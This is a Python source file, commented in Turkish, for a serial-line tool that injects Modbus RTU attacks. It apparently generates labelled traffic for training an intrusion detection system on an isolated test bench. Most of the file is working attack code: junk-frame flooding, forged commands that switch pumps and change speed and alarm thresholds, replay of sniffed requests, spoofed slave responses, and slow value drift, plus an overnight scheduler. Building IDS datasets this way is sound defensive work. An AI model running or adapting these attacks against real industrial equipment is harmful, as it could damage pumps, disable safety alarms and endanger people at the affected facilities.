"""Kablolu saldırı aracı (Pi 4, Waveshare #2). YALNIZ kendi izole test hattımızda kullanılır.

Araç, sahadaki bir saldırganın hatta yapabileceği manipülasyonları üretir ki IDS onları
yakalamayı öğrensin. Gönderdiği her çerçeveyi ve her olayın başını/sonunu loglar; sabah
etiketleme betiği bu logla dinleyici kaydını eşleştirir.

    Tek saldırı:  python -m saldiri.kablolu --port /dev/ttyUSB0 --kayit data/raw/G1 tek C2 --sure 20
    Gece planı:   python -m saldiri.kablolu --port /dev/ttyUSB0 --kayit data/raw/G1 gece --saat 9 --tohum 17
"""
from __future__ import annotations

import argparse
import json
import random
import threading
import time
from collections import deque
from pathlib import Path

import serial

from ortak import harita as H
from ortak.cozucu import Cerceve, Cozucu
from ortak.modbus_rtu import cerceve_olustur

SALDIRILAR = ["C1", "C2", "C3", "C4", "S2"]            # 21 Aralık kapsamı; S1/S3/C5 Faz 2


def yaz_cmd(adres: int, fc: int, reg: int, deger: int) -> bytes:
    return cerceve_olustur(adres, fc, reg.to_bytes(2, "big") + deger.to_bytes(2, "big"))


class Arac:
    def __init__(self, port: str, kayit: Path, tohum: int | None):
        self.s = serial.Serial(port, H.BAUD, parity=H.PARITE, timeout=0.001)
        kayit.mkdir(parents=True, exist_ok=True)
        self.log = open(kayit / "saldiri_log.jsonl", "a")
        self.r = random.Random(tohum)
        self.gecmis: deque[Cerceve] = deque(maxlen=400)
        self.son_bayt = time.monotonic()
        self.kilit = threading.Lock()
        self._dur = False
        threading.Thread(target=self._dinle, daemon=True).start()

    def _dinle(self) -> None:
        coz = Cozucu()
        while not self._dur:
            try:
                veri, t = self.s.read(256), time.time_ns()
            except (OSError, ValueError):            # port kapatıldı (kapat çağrıldı)
                return
            if veri:
                self.son_bayt = time.monotonic()
            for c in (coz.besle(veri, t) if veri else coz.sessizlik(t)):
                self.gecmis.append(c)

    def kaydet(self, **k) -> None:
        with self.kilit:
            self.log.write(json.dumps({"t_ns": time.time_ns(), **k}, ensure_ascii=False) + "\n")
            self.log.flush()

    def gonder(self, tur: str, ham: bytes) -> None:
        self.kaydet(olay="cerceve", tur=tur, ham=ham.hex())
        self.s.write(ham)

    def sessizligi_bekle(self, bosluk_s: float = 0.045, en_fazla: float = 2.0) -> None:
        """Araya girmeden önce hattın boşalmasını bekle (slave cevabı ~20 ms sonra gelir)."""
        son = time.monotonic() + en_fazla
        while time.monotonic() < son and time.monotonic() - self.son_bayt < bosluk_s:
            time.sleep(0.001)

    # ---- saldırılar: her biri `sure` saniye sürer, log'a baslangic/bitis yazar ----
    def calistir(self, tur: str, sure: float, **p) -> None:
        self.kaydet(olay="baslangic", tur=tur, parametre=p)
        getattr(self, "_" + tur)(sure, **p)
        self.kaydet(olay="bitis", tur=tur)

    def _C1(self, sure: float) -> None:
        """Sel. 19200 baud'da 8 baytlık istek ~4,6 ms sürer: teorik tavan ~150 çerçeve/s."""
        son, hiz = time.monotonic() + sure, self.r.uniform(50, 140)
        while time.monotonic() < son:
            if self.r.random() < 0.7:
                ham = yaz_cmd(self.r.randint(1, 3), 4, 0, 1)
            else:
                ham = bytes(self.r.randrange(256) for _ in range(8))   # çöp baytlar
            self.gonder("C1", ham)
            time.sleep(1 / hiz)

    def _C2(self, sure: float) -> None:
        """Sahte komut: pompa aç/kapa, hız, alarm eşiği. Sessiz aralığı bekleyip gönderir."""
        son = time.monotonic() + sure
        secim = [yaz_cmd(2, 5, 0, H.KAPALI), yaz_cmd(2, 5, 0, H.ACIK),
                 yaz_cmd(2, 6, 0, self.r.randrange(0, 101)),
                 yaz_cmd(1, 6, 0, self.r.randrange(300, 1000))]
        while time.monotonic() < son:
            self.sessizligi_bekle()
            self.gonder("C2", self.r.choice(secim))
            time.sleep(self.r.uniform(0.3, 1.5))

    def _C3(self, sure: float) -> None:
        """Replay: daha önce hatta görülmüş gerçek istekleri rastgele anda tekrar oynat.

        Gerçek replay saldırganı önce dinler: geçmiş boşsa dolana kadar bekler ve
        süre boyunca havuzu tazeler (yeni görülen istekler de oynatılabilir)."""
        son = time.monotonic() + sure
        while time.monotonic() < son:
            havuz = [c.ham for c in self.gecmis if c.crc_ok and c.yon == "istek"]
            if not havuz:                             # henüz yeterince dinlemedi
                time.sleep(0.2)
                continue
            self.sessizligi_bekle()
            self.gonder("C3", self.r.choice(havuz))
            time.sleep(self.r.uniform(0.2, 1.0))

    def _C4(self, sure: float) -> None:
        """Sahte cevap: master isteği görülür görülmez gerçek slave'den önce sahte cevap bas."""
        son = time.monotonic() + sure
        while time.monotonic() < son:
            istek = next((c for c in reversed(self.gecmis)
                          if c.crc_ok and c.yon == "istek" and c.fc == 4), None)
            if istek:
                sahte = round(self.r.uniform(0, 1000))
                self.gonder("C4", cerceve_olustur(istek.adres, 4, b"\x02" + sahte.to_bytes(2, "big")))
            time.sleep(self.r.uniform(0.3, 0.8))

    def _S2(self, sure: float, hedef: int = 1, adim: float = 0.1) -> None:
        """Yavaş değer kayması: fizik sınırları içinde, her adımda küçük sahte cevap sapması."""
        son, kayma = time.monotonic() + sure, 0.0
        while time.monotonic() < son:
            istek = next((c for c in reversed(self.gecmis)
                          if c.crc_ok and c.yon == "istek" and c.adres == hedef and c.fc == 4), None)
            if istek:
                kayma += adim
                taban = {1: 240, 3: 500}.get(hedef, 300)
                deger = max(0, min(1000, round(taban + kayma * 10)))
                self.gonder("S2", cerceve_olustur(hedef, 4, b"\x02" + deger.to_bytes(2, "big")))
            time.sleep(0.5)

    def kapat(self) -> None:
        self._dur = True
        time.sleep(0.05)                             # dinleyici iş parçacığı read'ten çıksın
        self.log.close()
        self.s.close()


def gece_plani(arac: Arac, saat: float, tohum: int | None) -> None:
    """Rastgele ama tekrar üretilebilir gece: saldırılar arasında en az birkaç dk normal trafik."""
    r = random.Random(tohum)
    arac.kaydet(olay="gece_basladi", tohum=tohum, saat=saat)
    bitis = time.monotonic() + saat * 3600
    time.sleep(min(120, saat * 3600 * 0.05))          # açılış referansı
    while time.monotonic() < bitis:
        tur = r.choice(SALDIRILAR)
        sure = {"C1": r.uniform(10, 30), "C2": r.uniform(20, 90), "C3": r.uniform(5, 15),
                "C4": r.uniform(10, 40), "S2": r.uniform(300, 700)}[tur]
        p = {"hedef": r.choice([1, 3]), "adim": r.choice([0.05, 0.1, 0.2])} if tur == "S2" else {}
        arac.calistir(tur, min(sure, bitis - time.monotonic()), **p)
        time.sleep(r.uniform(120, 300))               # normal trafik arası
    arac.kaydet(olay="gece_bitti")


def main() -> None:
    a = argparse.ArgumentParser()
    a.add_argument("--port", required=True)
    a.add_argument("--kayit", type=Path, required=True)
    a.add_argument("--tohum", type=int)
    alt = a.add_subparsers(dest="komut", required=True)
    t = alt.add_parser("tek", help="tek saldırı")
    t.add_argument("tur", choices=SALDIRILAR)
    t.add_argument("--sure", type=float, default=20)
    t.add_argument("--hedef", type=int, default=1)
    g = alt.add_parser("gece", help="gece planı")
    g.add_argument("--saat", type=float, default=9)
    p = a.parse_args()

    arac = Arac(p.port, p.kayit, p.tohum)
    print(f"saldiri araci hazir: {p.port} -> {p.kayit/'saldiri_log.jsonl'}", flush=True)
    try:
        if p.komut == "tek":
            kw = {"hedef": p.hedef} if p.tur == "S2" else {}
            arac.calistir(p.tur, p.sure, **kw)
        else:
            gece_plani(arac, p.saat, p.tohum)
    except KeyboardInterrupt:
        pass
    finally:
        arac.kapat()


if __name__ == "__main__":
    main()
